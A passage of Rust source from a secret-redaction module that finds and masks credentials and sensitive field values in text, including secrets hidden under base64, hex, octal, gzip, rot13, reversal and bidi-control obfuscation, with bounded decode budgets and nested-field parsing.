                    pos = advance_pos_boundary(s, pos, after_eq);
                    continue;
                }
                let eff_val_end =
                    trim_invalid_auth_obs_fold(s, whole.start(), val_m.start(), val_m.end());
                if eff_val_end > val_m.start() {
                    let (_, core_val) = strip_leading_auth_ws(&s[val_m.start()..eff_val_end]);
                    let (_, inner, _, _) = split_value_quotes(core_val);
                    if !inner.trim().is_empty()
                        && !crate::secret_corpus::is_redaction_marker(inner.trim())
                    {
                        return true;
                    }
                }
                pos = advance_pos_boundary(s, pos, whole.end());
            } else {
                break;
            }
        }
    }
    {
        let mut pos = 0usize;
        while pos < s.len()
            && let Some(caps) = SECRET_FIELD_RULE.captures_at(s, pos)
        {
            let (Some(whole), Some(prefix_m), Some(key_m), Some(val_m)) =
                (caps.get(0), caps.get(1), caps.get(2), caps.get(3))
            else {
                break;
            };
            if crate::scan_view::is_comparison_assignment(prefix_m.as_str(), val_m.as_str()) {
                let (after_eq, secret_rep) = if should_skip_secret_field_key(key_m.as_str()) {
                    let eq_len = val_m
                        .as_str()
                        .bytes()
                        .take_while(|&b| b == b'=')
                        .count()
                        .max(1);
                    (val_m.start() + eq_len, None)
                } else {
                    comparison_secret_replacement(
                        s,
                        val_m.start(),
                        val_m.as_str(),
                        Operators::Mask,
                        false,
                    )
                };
                if secret_rep.is_some() {
                    return true;
                }
                pos = advance_pos_boundary(s, pos, after_eq);
                continue;
            }
            if should_skip_secret_field_key(key_m.as_str()) {
                pos = advance_pos_boundary(s, pos, val_m.start());
                continue;
            }
            let (_, inner, _, _) =
                split_value_quotes(strip_leading_bs_continuations(val_m.as_str()));
            if !inner.is_empty() && !crate::secret_corpus::is_redaction_marker(inner) {
                return true;
            }
            pos = advance_pos_boundary(s, pos, whole.end());
        }
    }
    if !collect_kv_pair_value_spans(s, context, Operators::Mask).is_empty() {
        return true;
    }
    if mask_yaml_block_scalars(s, context, Operators::Mask) != s {
        return true;
    }
    for caps in OBFUSCATED_QUOTED_FIELD_RULE.captures_iter(s) {
        let (Some(key_m), Some(val_m)) = (caps.get(1), caps.get(3)) else {
            continue;
        };
        let raw_val = val_m.as_str();
        let (_, inner, _, _) = split_value_quotes(raw_val);
        if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner) {
            continue;
        }
        let kind = if raw_val.starts_with(['"', '\'', '\\']) {
            quoted_fields::ValueKind::Text
        } else if matches!(raw_val, "true" | "false" | "null")
            || raw_val
                .bytes()
                .all(|b| b.is_ascii_digit() || b == b'.' || b == b'-')
        {
            quoted_fields::ValueKind::Literal
        } else {
            quoted_fields::ValueKind::Text
        };
        if quoted_fields::masks_field(key_m.as_str(), kind, context) {
            return true;
        }
    }
    if context.configured_keys_active && has_field_syntax(s) {
        for pattern in FIELDS.iter() {
            let mut pos = 0usize;
            while pos < s.len()
                && let Some(caps) = pattern.captures_at(s, pos)
            {
                let (Some(whole), Some(key_m), Some(sep_m)) =
                    (caps.get(0), caps.get(1), caps.get(2))
                else {
                    break;
                };
                let key = key_m.as_str().trim_start_matches('-');
                let val_start = sep_m.end();
                let raw_val = &s[val_start..whole.end()];
                if crate::scan_view::is_comparison_assignment(sep_m.as_str(), raw_val) {
                    let (after_eq, secret_rep) = if !is_sensitive_key(key, context) {
                        let eq_len = raw_val.bytes().take_while(|&b| b == b'=').count().max(1);
                        (val_start + eq_len, None)
                    } else {
                        comparison_secret_replacement(s, val_start, raw_val, Operators::Mask, false)
                    };
                    if secret_rep.is_some() {
                        return true;
                    }
                    pos = advance_pos_boundary(s, pos, after_eq);
                    continue;
                }
                let (_, inner, _, _) = split_value_quotes(raw_val);
                if !inner.is_empty()
                    && !crate::secret_corpus::is_redaction_marker(inner)
                    && is_sensitive_key(key, context)
                {
                    return true;
                }
                pos = advance_pos_boundary(s, pos, val_start);
            }
        }
    }
    if let Some((engine, _)) = dlp {
        let (matches, bounds_exceeded) = engine.scan_bounded(s);
        if bounds_exceeded
            || matches
                .iter()
                .any(|m| matches!(m.category, crate::dlp::DlpCategory::Secret))
        {
            return true;
        }
    }
    false
}

fn decoded_contains_secret(
    text: &str,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> bool {
    if text.len() < 6 || !is_clean_decoded_utf8(text) {
        return false;
    }
    if decoded_view_contains_secret(text, context, dlp) {
        return true;
    }
    let stripped = strip_obfuscation_view(text);
    if stripped.is_modified() && decoded_view_contains_secret(stripped.as_str(), context, dlp) {
        return true;
    }
    if has_confusable_chars(text) {
        let folded = strip_obfuscation_and_fold_view(text);
        if folded.is_modified() && decoded_view_contains_secret(folded.as_str(), context, dlp) {
            return true;
        }
    }
    if text.contains(crate::scan_view::RTL_BIDI_CONTROLS) {
        let rlo_views = build_reversed_rlo_views(text);
        if rlo_views.bounds_exceeded {
            return true;
        }
        for rlo in &rlo_views.views {
            if decoded_view_contains_secret(&rlo.text, context, dlp) {
                return true;
            }
        }
    }
    false
}

struct EncodedBudget {
    remaining: usize,
    exhausted: bool,
    /// Per-candidate decode-depth overflow flag (FB-R3). Set when a single
    /// candidate exceeds [`MAX_ENCODED_DEPTH`] so ONLY that candidate is
    /// bounded/masked without poisoning `remaining` / `exhausted` for
    /// subsequent unrelated encoded runs.
    candidate_depth_exceeded: bool,
}

fn check_encoded_bytes(
    bytes: Vec<u8>,
    depth: u8,
    budget: &mut EncodedBudget,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> bool {
    if bytes.len() > budget.remaining {
        budget.remaining = 0;
        budget.exhausted = true;
        return false;
    }
    budget.remaining -= bytes.len();
    if depth < MAX_ENCODED_DEPTH
        && let Some(decomp) = try_decompress_gzip_or_zlib(&bytes, MAX_ENCODED_DECODED_BYTES)
        && check_encoded_bytes(decomp, depth + 1, budget, context, dlp)
    {
        return true;
    }
    if budget.exhausted || budget.candidate_depth_exceeded {
        return false;
    }
    let Ok(text) = std::str::from_utf8(&bytes) else {
        return false;
    };
    if decoded_contains_secret(text, context, dlp) {
        return true;
    }
    if depth >= MAX_ENCODED_DEPTH {
        let trimmed = text.trim();
        let another_layer = trimmed.len() >= 12
            && trimmed.len() <= MAX_ENCODED_CANDIDATE_BYTES
            && [
                decode_base64_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
                decode_base32_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
                decode_hex_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
                decode_octal_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
            ]
            .into_iter()
            .flatten()
            .next()
            .is_some();
        if another_layer {
            // FB-R3: isolate depth overflow to the current candidate without
            // zeroing the shared byte budget or marking it globally exhausted.
            budget.candidate_depth_exceeded = true;
        }
        return false;
    }
    let rot = rot13_str(text);
    if rot != text && decoded_contains_secret(&rot, context, dlp) {
        return true;
    }
    let rev = reverse_chars(text);
    if rev != text && decoded_contains_secret(&rev, context, dlp) {
        return true;
    }
    let trimmed = text.trim();
    if trimmed.len() >= 12 && trimmed.len() <= MAX_ENCODED_CANDIDATE_BYTES {
        for decoded in [
            decode_base64_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
            decode_base32_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
            decode_hex_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
            decode_octal_flex(trimmed, MAX_ENCODED_DECODED_BYTES),
        ]
        .into_iter()
        .flatten()
        {
            if check_encoded_bytes(decoded, depth + 1, budget, context, dlp) {
                return true;
            }
            if budget.exhausted || budget.candidate_depth_exceeded {
                return false;
            }
        }
    }
    false
}

fn is_rot13_hex_candidate(s: &str) -> bool {
    s.len() >= MIN_HEX_DECODED_BYTES * 2
        && s.len().is_multiple_of(2)
        && s.bytes()
            .all(|b| b.is_ascii_digit() || matches!(b, b'n'..=b's' | b'N'..=b'S'))
}

fn encoded_candidate_matches(
    cand: &str,
    budget: &mut EncodedBudget,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> bool {
    if cand.len() < 12 || cand.len() > MAX_ENCODED_CANDIDATE_BYTES {
        return false;
    }
    if cand.len() > 256 && cand.bytes().all(|b| b == cand.as_bytes()[0]) {
        return false;
    }
    let mut layer1: Vec<Vec<u8>> = Vec::new();
    if let Some(b) = decode_hex_flex(cand, MAX_ENCODED_DECODED_BYTES) {
        layer1.push(b);
    }
    if let Some(b) = decode_octal_flex(cand, MAX_ENCODED_DECODED_BYTES) {
        layer1.push(b);
    }
    if let Some(b) = decode_base64_flex(cand, MAX_ENCODED_DECODED_BYTES) {
        layer1.push(b);
    }
    if let Some(b) = decode_base32_flex(cand, MAX_ENCODED_DECODED_BYTES) {
        layer1.push(b);
    }
    for bytes in layer1 {
        if check_encoded_bytes(bytes, 1, budget, context, dlp) {
            return true;
        }
        if budget.exhausted || budget.candidate_depth_exceeded {
            return false;
        }
    }
    // Depth-2 reversed-encoding candidates (`base64|rev`, `base32|rev`) and
    // `hex|rot13` (no further Layer 2 recursion beyond depth 2).
    if cand
        .bytes()
        .all(|b| is_b64_like_byte(b) || matches!(b, b'\r' | b'\n'))
    {
        let rev = reverse_chars(cand);
        if let Some(bytes) = decode_base64_flex(&rev, MAX_ENCODED_DECODED_BYTES)
            && check_encoded_bytes(bytes, MAX_ENCODED_DEPTH, budget, context, dlp)
        {
            return true;
        }
        if budget.exhausted || budget.candidate_depth_exceeded {
            return false;
        }
        if let Some(bytes) = decode_base32_flex(&rev, MAX_ENCODED_DECODED_BYTES)
            && check_encoded_bytes(bytes, MAX_ENCODED_DEPTH, budget, context, dlp)
        {
            return true;
        }
        if budget.exhausted || budget.candidate_depth_exceeded {
            return false;
        }
    }
    if is_rot13_hex_candidate(cand)
        && let Some(bytes) = decode_hex_flex(&rot13_str(cand), MAX_ENCODED_DECODED_BYTES)
        && check_encoded_bytes(bytes, MAX_ENCODED_DEPTH, budget, context, dlp)
    {
        return true;
    }
    false
}

/// Push sub-slices of a contiguous `[A-Za-z0-9+/=_-]` run split on internal
/// `=` separators (preserving trailing padding like `H4sI...==` and leading
/// padding like `==...Is4H`).
fn collect_eq_split_spans(text: &str, start: usize, end: usize, out: &mut Vec<(usize, usize)>) {
    let bytes = text.as_bytes();
    let mut sub_start = start;
    let mut i = start;
    // Preserve leading `=` padding (e.g. `base64|rev` starting with `==`).
    while i < end && bytes[i] == b'=' {
        i += 1;
    }
    while i < end {
        if bytes[i] == b'=' && i > sub_start {
            let mut eq_end = i;
            while eq_end < end && bytes[eq_end] == b'=' {
                eq_end += 1;
            }
            if eq_end < end {
                if eq_end - sub_start >= 12 {
                    out.push((sub_start, eq_end));
                }
                // For `key===...` (assignment `=` followed by reversed b64
                // padding `==`), keep the extra `=` bytes with the RHS slice.
                sub_start = if eq_end - i > 1 { i + 1 } else { eq_end };
                i = eq_end;
                continue;
            }
            break;
        }
        i += 1;
    }
    if end - sub_start >= 12 {
        out.push((sub_start, end));
        // If `sub_start` kept leading `=` from `key===...rev_b64`, also test
        // stripping excessive leading `=` down to the token body.
        let mut trim_eq = sub_start;
        while trim_eq < end && bytes[trim_eq] == b'=' {
            trim_eq += 1;
        }
        if trim_eq > sub_start && trim_eq - sub_start > 2 && end - trim_eq >= 12 {
            out.push((trim_eq, end));
        }
    }
}

/// Bounded 2-layer encoded-secret scanner (`R16-01`, `R16-02`, `R17-04`).
/// Masks original encoded spans only when decoded UTF-8 matches a canonical
/// secret token, PEM block, password hash, auth header, sensitive `KEY=VALUE`
/// assignment, or DLP `DlpCategory::Secret`.
fn mask_encoded_secrets(
    text: &str,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> String {
    if text.len() < 12 {
        return text.to_owned();
    }
    let bytes = text.as_bytes();
    let mut spans: Vec<(usize, usize)> = Vec::new();
    let mut tested = 0usize;
    let mut budget = EncodedBudget {
        remaining: MAX_ENCODED_TOTAL_DECODED_BYTES,
        exhausted: false,
        candidate_depth_exceeded: false,
    };
    let bounds_spans = std::cell::RefCell::new(Vec::new());

    let try_span = |s: usize,
                    e: usize,
                    tested: &mut usize,
                    budget: &mut EncodedBudget,
                    spans: &mut Vec<(usize, usize)>|
     -> bool {
        if s >= e || e > text.len() {
            return false;
        }
        if *tested >= MAX_ENCODED_CANDIDATES || budget.exhausted || budget.remaining == 0 {
            bounds_spans.borrow_mut().push((s, e));
            return false;
        }
        let cand = &text[s..e];
        if cand.len() < 12 {
            return false;
        }
        if cand.len() > MAX_ENCODED_CANDIDATE_BYTES {
            bounds_spans.borrow_mut().push((s, e));
            return false;
        }
        if cand.len() > 256 && cand.bytes().all(|b| b == cand.as_bytes()[0]) {
            return false;
        }
        *tested += 1;
        budget.candidate_depth_exceeded = false;
        let matched = encoded_candidate_matches(cand, budget, context, dlp);
        let depth_exceeded = std::mem::take(&mut budget.candidate_depth_exceeded);
        if budget.exhausted || depth_exceeded {
            // Includes per-candidate depth overflow (FB-R3) and shared byte
            // exhaustion inside the recursive decoder. Mask this candidate
            // without poisoning subsequent unrelated runs on depth overflow.
            bounds_spans.borrow_mut().push((s, e));
        }
        if matched {
            spans.push((s, e));
            return true;
        }
        false
    };

    // 1. Escape dumps (`\xHH`, `\OOO`), space-separated hex pairs, and `od -b` runs.
    let maybe_sep_encoded = bytes.contains(&b'\\')
        || bytes.iter().filter(|&&b| b == b' ').count() >= MIN_HEX_DECODED_BYTES - 1;
    if maybe_sep_encoded {
        let mut i = 0usize;
        while i < bytes.len() {
            if bytes[i] == b'\\' && i + 4 <= bytes.len() {
                if matches!(bytes[i + 1], b'x' | b'X')
                    && hex_nibble(bytes[i + 2]).is_some()
                    && hex_nibble(bytes[i + 3]).is_some()
                {
                    let start = i;
                    let mut end = i;
                    let mut count = 0usize;
                    while i + 4 <= bytes.len()
                        && bytes[i] == b'\\'
                        && matches!(bytes[i + 1], b'x' | b'X')
                        && hex_nibble(bytes[i + 2]).is_some()
                        && hex_nibble(bytes[i + 3]).is_some()
                    {
                        i += 4;
                        end = i;
                        count += 1;
                        if i < bytes.len() && bytes[i] == b' ' {
                            i += 1;
                        }
                    }
                    if count >= MIN_HEX_DECODED_BYTES {
                        try_span(start, end, &mut tested, &mut budget, &mut spans);
                    }
                    i = end.max(start + 1);
                    continue;
                }
                if parse_octal_triple(bytes[i + 1], bytes[i + 2], bytes[i + 3]).is_some() {
                    let start = i;
                    let mut end = i;
                    let mut count = 0usize;
                    while i + 4 <= bytes.len()
                        && bytes[i] == b'\\'
                        && parse_octal_triple(bytes[i + 1], bytes[i + 2], bytes[i + 3]).is_some()
                    {
                        i += 4;
                        end = i;
                        count += 1;
                        if i < bytes.len() && bytes[i] == b' ' {
                            i += 1;
                        }
                    }
                    if count >= MIN_BASE_DECODED_BYTES {
                        try_span(start, end, &mut tested, &mut budget, &mut spans);
                    }
                    i = end.max(start + 1);
                    continue;
                }
            }
            if hex_nibble(bytes[i]).is_some() && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric()) {
                // Space-separated hex bytes (`73 6b 2d ...`).
                let start = i;
                let mut end = i;
                let mut count = 0usize;
                let mut j = i;
                while j + 2 <= bytes.len()
                    && hex_nibble(bytes[j]).is_some()
                    && hex_nibble(bytes[j + 1]).is_some()
                    && (j + 2 == bytes.len() || !bytes[j + 2].is_ascii_alphanumeric())
                {
                    j += 2;
                    end = j;
                    count += 1;
                    if j < bytes.len() && bytes[j] == b' ' {
                        j += 1;
                    } else {
                        break;
                    }
                }
                if count >= MIN_HEX_DECODED_BYTES {
                    try_span(start, end, &mut tested, &mut budget, &mut spans);
                    i = end;
                    continue;
                }
            }
            if matches!(bytes[i], b'0'..=b'3') && (i == 0 || !bytes[i - 1].is_ascii_alphanumeric())
            {
                // Single-line or multi-line `od -b` / `od -to1` 3-digit octal runs.
                let start = i;
                let mut end = i;
                let mut count = 0usize;
                let mut j = i;
                loop {
                    while j < bytes.len() && bytes[j] == b' ' {
                        j += 1;
                    }
                    if j + 3 <= bytes.len()
                        && parse_octal_triple(bytes[j], bytes[j + 1], bytes[j + 2]).is_some()
                        && (j + 3 == bytes.len() || !bytes[j + 3].is_ascii_alphanumeric())
                    {
                        j += 3;
                        end = j;
                        count += 1;
                        continue;
                    }
                    if j < bytes.len() && matches!(bytes[j], b'\r' | b'\n') {
                        let mut k = j;
                        while k < bytes.len() && matches!(bytes[k], b'\r' | b'\n' | b' ') {
                            k += 1;
                        }
                        // Skip optional 6..=8-digit octal offset on continuation line.
                        let off_start = k;
                        while k < bytes.len() && matches!(bytes[k], b'0'..=b'7') {
                            k += 1;
                        }
                        if (6..=8).contains(&(k - off_start)) && k < bytes.len() && bytes[k] == b' '
                        {
                            while k < bytes.len() && bytes[k] == b' ' {
                                k += 1;
                            }
                            if k + 3 <= bytes.len()
                                && parse_octal_triple(bytes[k], bytes[k + 1], bytes[k + 2])
                                    .is_some()
                                && (k + 3 == bytes.len() || !bytes[k + 3].is_ascii_alphanumeric())
                            {
                                j = k;
                                continue;
                            }
                        }
                    }
                    break;
                }
                if count >= MIN_HEX_DECODED_BYTES {
                    try_span(start, end, &mut tested, &mut budget, &mut spans);
                    i = end;
                    continue;
                }
            }
            i += 1;
        }
    }

    // 2. Contiguous base64/base32/hex runs (including line-wrapped blocks).
    let mut i = 0usize;
    while i < bytes.len() {
        if !is_b64_like_byte(bytes[i]) {
            i += 1;
            continue;
        }
        let run_start = i;
        while i < bytes.len() && is_b64_like_byte(bytes[i]) {
            i += 1;
        }
        let run_end = i;
        if run_end - run_start > MAX_ENCODED_CANDIDATE_BYTES {
            bounds_spans.borrow_mut().push((run_start, run_end));
            continue;
        }
        // Check for line-wrapped base64/base32/hex blocks (e.g. `base64 -w 76`).
        let first_len = run_end - run_start;
        if first_len >= 16
            && run_end < bytes.len()
            && matches!(bytes[run_end], b'\r' | b'\n')
            && !bytes[run_start..run_end].ends_with(b"=")
        {
            let mut block_end = run_end;
            let mut prev_end = run_end;
            let mut lines = 1usize;
            let mut last_short_alpha = false;
            let mut scan = run_end;
            while scan < bytes.len() {
                if block_end - run_start >= MAX_ENCODED_CANDIDATE_BYTES {
                    bounds_spans.borrow_mut().push((run_start, block_end));
                    break;
                }
                let mut nl_end = scan;
                if bytes[nl_end] == b'\r' {
                    nl_end += 1;
                }
                if nl_end < bytes.len() && bytes[nl_end] == b'\n' {
                    nl_end += 1;
                } else {
                    break;
                }
                let next_start = nl_end;
                let mut next_end = next_start;
                while next_end < bytes.len() && is_b64_like_byte(bytes[next_end]) {
                    next_end += 1;
                }
                let next_len = next_end - next_start;
                if next_len == 0 || next_len > first_len {
                    break;
                }
                if next_end < bytes.len() && !matches!(bytes[next_end], b'\r' | b'\n') {
                    // Not a continuation line: do not reject or mask its bytes
                    // as part of this block.
                    break;
                }
                if block_end - run_start + next_len + 2 > MAX_ENCODED_CANDIDATE_BYTES {
                    bounds_spans.borrow_mut().push((run_start, next_end));
                    break;
                }
                prev_end = block_end;
                block_end = next_end;
                lines += 1;
                let next_slice = &bytes[next_start..next_end];
                last_short_alpha =
                    next_len < first_len && next_slice.iter().all(u8::is_ascii_alphabetic);
                scan = next_end;
                if next_len < first_len || next_slice.ends_with(b"=") {
                    break;
                }
            }
            if lines >= 2 {
                if try_span(run_start, block_end, &mut tested, &mut budget, &mut spans) {
                    i = block_end;
                    continue;
                }
                if last_short_alpha
                    && try_span(run_start, prev_end, &mut tested, &mut budget, &mut spans)
                {
                    i = prev_end;
                    continue;
                }
            }
        }
        let mut sub_spans = Vec::new();
        collect_eq_split_spans(text, run_start, run_end, &mut sub_spans);
        for (ss, se) in sub_spans {
            // try_span records every candidate rejected after count/budget
            // exhaustion, so later uninspected fragments cannot leak.
            try_span(ss, se, &mut tested, &mut budget, &mut spans);
        }
    }

    spans.extend(bounds_spans.into_inner());
    if spans.is_empty() {
        text.to_owned()
    } else {
        spans.sort_unstable();
        replace_sorted_spans(text, spans, MASK)
    }
}

fn redact_text_with_context(
    input: &str,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> String {
    let mut text = redact_text(input);
    if context.configured_keys_active {
        if has_obfuscation_chars(&text) || has_confusable_chars(&text) {
            text = mask_obfuscated_spans(&text, context, Operators::Mask);
        }
        if has_field_syntax(&text) {
            text = apply_field_rules(text, context, Operators::Mask);
        }
    }
    if let Some((engine, include_pii)) = dlp {
        let (scrubbed, count) = engine.redact_matching(&text, MASK, |cat| {
            cat == crate::dlp::DlpCategory::Secret
                || (include_pii && cat == crate::dlp::DlpCategory::Pii)
        });
        if count > 0 {
            text = scrubbed;
        }
        text = mask_encoded_secrets(&text, context, Some((engine, include_pii)));
    }
    text
}

fn apply_field_rules(text: String, context: &RedactionContext, operators: Operators) -> String {
    // Mask YAML block scalars BEFORE container scanning so nested configured
    // keys under sensitive YAML parents keep their block scalar body masked (W14).
    let text = mask_yaml_block_scalars(&text, context, operators);
    // Configured names can hold whole arrays and objects too.
    let needs_containers = text.contains([':', '='])
        && (text.contains(['[', '{', ','])
            || text.contains(['\n', '\r'])
            || text.contains("\\n")
            || text.contains("\\r"));
    let mut text = if needs_containers {
        let policy = match operators {
            Operators::Mask => crate::secret_containers::UnclosedPolicy::ToEndOfText,
            Operators::Keep => crate::secret_containers::UnclosedPolicy::SingleLine,
        };
        crate::secret_containers::mask_secret_containers_with_policy(
            &text,
            MASK,
            policy,
            |name| match operators {
                Operators::Mask => is_sensitive_key(name, context),
                Operators::Keep => {
                    !crate::secret_corpus::is_excluded_judge_name(name)
                        && is_sensitive_key(name, context)
                }
            },
            |value| match operators {
                Operators::Mask => Some(MASK.to_owned()),
                Operators::Keep => {
                    if crate::judge_mask::contains_shell_expression(value, false)
                        || crate::secret_corpus::looks_like_path_or_url(value)
                    {
                        None
                    } else {
                        Some(file_mask(value))
                    }
                }
            },
        )
    } else {
        text
    };
    text = mask_multiline_secret_assignments(&text, context, operators);
    text = mask_bracketed_secret_assignments(&text, context, operators);
    text = mask_xml_secret_tags(&text, context, operators);
    text = mask_kv_pair_objects(&text, context, operators);
    text = mask_yaml_block_scalars(&text, context, operators);
    let field_patterns = match operators {
        Operators::Mask => FIELDS.iter(),
        Operators::Keep => FIELDS_KEEP.iter(),
    };
    for pattern in field_patterns {
        let mut scan = QuoteScan::default();
        let mut out = String::with_capacity(text.len());
        let mut copied = 0usize;
        let mut pos = 0usize;
        while pos < text.len()
            && let Some(capture) = pattern.captures_at(&text, pos)
        {
            let whole = capture.get(0).expect("configured field match");
            let key_m = capture.get(1).expect("configured field key");
            let sep_m = capture.get(2).expect("configured field sep");
            let key = key_m.as_str().trim_start_matches('-');
            let val_start = sep_m.end();
            let value = &text[val_start..whole.end()];
            if crate::scan_view::is_comparison_assignment(sep_m.as_str(), value) {
                let (after_eq, secret_rep) = if !is_sensitive_key(key, context)
                    || (operators == Operators::Keep
                        && crate::secret_corpus::is_excluded_judge_name(key))
                {
                    let eq_len = value.bytes().take_while(|&b| b == b'=').count().max(1);
                    (val_start + eq_len, None)
                } else {
                    comparison_secret_replacement(&text, val_start, value, operators, false)
                };
                if let Some((rs, re, rep)) = secret_rep {
                    out.push_str(&text[copied..rs]);
                    out.push_str(&rep);
                    copied = re;
                    pos = advance_pos_boundary(&text, pos, re);
                } else {
                    pos = advance_pos_boundary(&text, pos, after_eq);
                }
                continue;
            }
            if operators == Operators::Keep
                && matches!(
                    crate::secret_corpus::normalized_key(key).as_str(),
                    "cookie"
                        | "cookie2"
                        | "setcookie"
                        | "setcookie2"
                        | "wwwauthenticate"
                        | "proxyauthenticate"
                )
                && sep_m.as_str().contains(':')
                && !key_m.as_str().starts_with(['"', '\''])
            {
                // Unquoted `Cookie: ...` / `Set-Cookie: ...` / auth challenge
                // headers are already masked per-pair by `mask_cookie_pairs_keep`
                // without eating shell operators or trailing commands.
                pos = advance_pos_boundary(&text, pos, val_start);
                continue;
            }
            let core_value = strip_leading_bs_continuations(value);
            let (open, inner, _, single_quoted) = split_value_quotes(core_value);
            let quoted = !open.is_empty();
            let (effective_inner, trailing_parens) = if quoted {
                (inner, "")
            } else {
                crate::judge_mask::trim_unbalanced_trailing_parens(inner)
            };
            let whole_end = whole.end();
            let trailing = &text[whole_end - trailing_parens.len()..];
            let effective_value = &core_value[..core_value.len() - trailing_parens.len()];
            if is_sensitive_key(key, context)
                && !effective_inner.is_empty()
                && !crate::secret_corpus::is_redaction_marker(effective_inner)
                && (operators == Operators::Mask
                    || (!blank_quoted(core_value)
                        && !crate::secret_corpus::is_excluded_judge_name(key)
                        && !crate::secret_corpus::looks_like_path_or_url(effective_inner)
                        && !crate::judge_mask::contains_shell_expression(
                            effective_inner,
                            single_quoted,
                        )
                        && !crate::judge_mask::is_benign_python_prefixed_literal(effective_value)
                        && !crate::secret_corpus::is_judge_regex_value_fragment(
                            effective_inner,
                            quoted,
                            trailing,
                        )
                        && (quoted
                            || !crate::judge_mask::is_code_expression_rhs(
                                effective_inner,
                                trailing,
                            ))))
            {
                let effective_val_start = val_start + (value.len() - core_value.len());
                if operators == Operators::Keep
                    && holds_operator(effective_value)
                    && opens_at_closing_quote(
                        &mut scan,
                        &text,
                        effective_val_start,
                        effective_value,
                    )
                {
                    pos = advance_pos_boundary(&text, pos, val_start);
                    continue;
                }
                let masked = match operators {
                    Operators::Mask => MASK.to_owned(),
                    Operators::Keep => file_mask(effective_value),
                };
                out.push_str(&text[copied..whole.start()]);
                match operators {
                    Operators::Mask => {
                        out.push_str(&format!("{}{}{}", key_m.as_str(), sep_m.as_str(), masked))
                    }
                    Operators::Keep => out.push_str(&format!(
                        "{}{}{}{trailing_parens}",
                        key_m.as_str(),
                        sep_m.as_str(),
                        masked
                    )),
                }
                copied = whole.end();
                pos = advance_pos_boundary(&text, pos, whole.end());
            } else {
                pos = advance_pos_boundary(&text, pos, whole.end());
            }
        }
        if copied > 0 {
            out.push_str(&text[copied..]);
            text = out;
        }
    }
    if let Cow::Owned(masked) = quoted_fields::mask_quoted_fields(&text, context, operators) {
        text = masked;
    }
    text
}

/// A field the nested overlay reads ([`form_fields`]): its name and separator
/// as the form's pattern matched them, its value, and the value's inner text
/// (between its quotes, or all of a bare run).
#[derive(Clone, Debug, PartialEq, Eq)]
struct NestedField {
    name: std::ops::Range<usize>,
    separator: std::ops::Range<usize>,
    value: std::ops::Range<usize>,
    inner: std::ops::Range<usize>,
    quoted: bool,
}

impl NestedField {
    /// Name, separator and value.
    fn span(&self) -> std::ops::Range<usize> {
        self.name.start..self.value.end
    }
}

/// Why the overlay leaves a sensitive field as it stands (the output equals
/// master's there).
#[derive(Clone, Debug, PartialEq, Eq)]
enum NestedSkip {
    /// The value, or a quoted value's inner text, is not one token ([`is_token`]).
    NotToken,
    /// A bare value's run stops inside a word (at a quote, backslash or shell
    /// operator that is not an enclosing value's own closing quote), so the
    /// token would be only part of that word: nothing shorter is masked.
    WordContinues,
    /// The token starts with `--`, so it would be a long-argument name.
    LongArgumentName,
    /// The token is followed by optional white space and `=` or `:`, so it
    /// would be an assignment name.
    AssignmentName,
    /// Its token lies where a property name may stand, as written or decoded
    /// ([`kept_spans`]): a key is never rewritten, so two keys never collapse
    /// into one.
    PropertyName,
    /// Its token lies inside a document embedded in a JSON string literal
    /// ([`kept_spans`]): master's output, as for embedded JSON.
    EmbeddedDocument,
    /// More than [`NESTED_OWNER_LIMIT`] other fields contain or cross its start.
    TooManyOwners,
    /// It partially overlaps this other field's span (name to value end):
    /// neither inside that field's inner text nor apart from it.
    Overlap(std::ops::Range<usize>),
    /// It lies inside no other field's inner text: a top-level field is
    /// master's to mask.
    NotNested,
}

/// What the overlay decided for one sensitive field: the span it masks, or why
/// it skips the field.
#[derive(Clone, Debug, PartialEq, Eq)]
struct NestedDecision {
    field: NestedField,
    outcome: Result<std::ops::Range<usize>, NestedSkip>,
}

/// The most other fields that may be active around a candidate before it is
/// skipped (equals master), so each candidate's ownership check reads at
/// most this many fields.
const NESTED_OWNER_LIMIT: usize = 16;

/// One token: a nonempty run with no white space, quote, backslash, shell
/// operator, `,`, `}`, `]`, `=` or `:` (the three forms' bare runs share
/// every other character, and a separator or backslash never belongs to one).
fn is_token(text: &str) -> bool {
    !text.is_empty()
        && text.chars().all(|c| {
            !c.is_whitespace()
                && !matches!(
                    c,
                    '"' | '\'' | '\\' | ';' | '&' | '|' | '<' | '>' | ',' | '}' | ']' | '=' | ':'
                )
        })
}

/// Every field of one of [`NESTED_FORMS`] in `text`, at any depth: a field's
/// value is read where its separator ends ([`value_span`]), and the fields
/// inside the value's inner text are read before the pass goes on after the
/// whole value, so a field inside never runs past that value nor touches its
/// quotes. A name with no value there is passed over at its value position.
/// Each character is read a bounded number of times.
fn form_fields(text: &str, name_pattern: &Regex, form: Bare) -> Vec<NestedField> {
    let mut ends = ValueEnds::new(form);
    let mut fields = Vec::new();
    let mut from = 0;
    // The values the pass is inside, innermost last: where each one's inner
    // text ends (the search stops there) and where the value ends (the search
    // goes on there after it).
    let mut inside: Vec<(usize, usize)> = Vec::new();
    loop {
        let limit = inside
            .last()
            .map_or(text.len(), |&(inner_end, _)| inner_end);
        let Some(capture) = name_pattern.captures_at(&text[..limit], from) else {
            let Some((_, value_end)) = inside.pop() else {
                break;
            };
            from = value_end;
            continue;
        };
        let (Some(whole), Some(name), Some(separator)) =
            (capture.get(0), capture.get(1), capture.get(2))
        else {
            break;
        };
        let value_at = whole.end();
        let Some(span) = value_span(text, value_at, limit, &mut ends) else {
            from = value_at;
            continue;
        };
        fields.push(NestedField {
            name: name.range(),
            separator: separator.range(),
            value: value_at..span.end,
            inner: span.inner.clone(),
            quoted: span.inner.start != value_at,
        });
        inside.push((span.inner.end, span.end));
        from = span.inner.start;
    }
    fields
}

/// Disjoint byte ranges of a text, in order, where the overlay leaves the
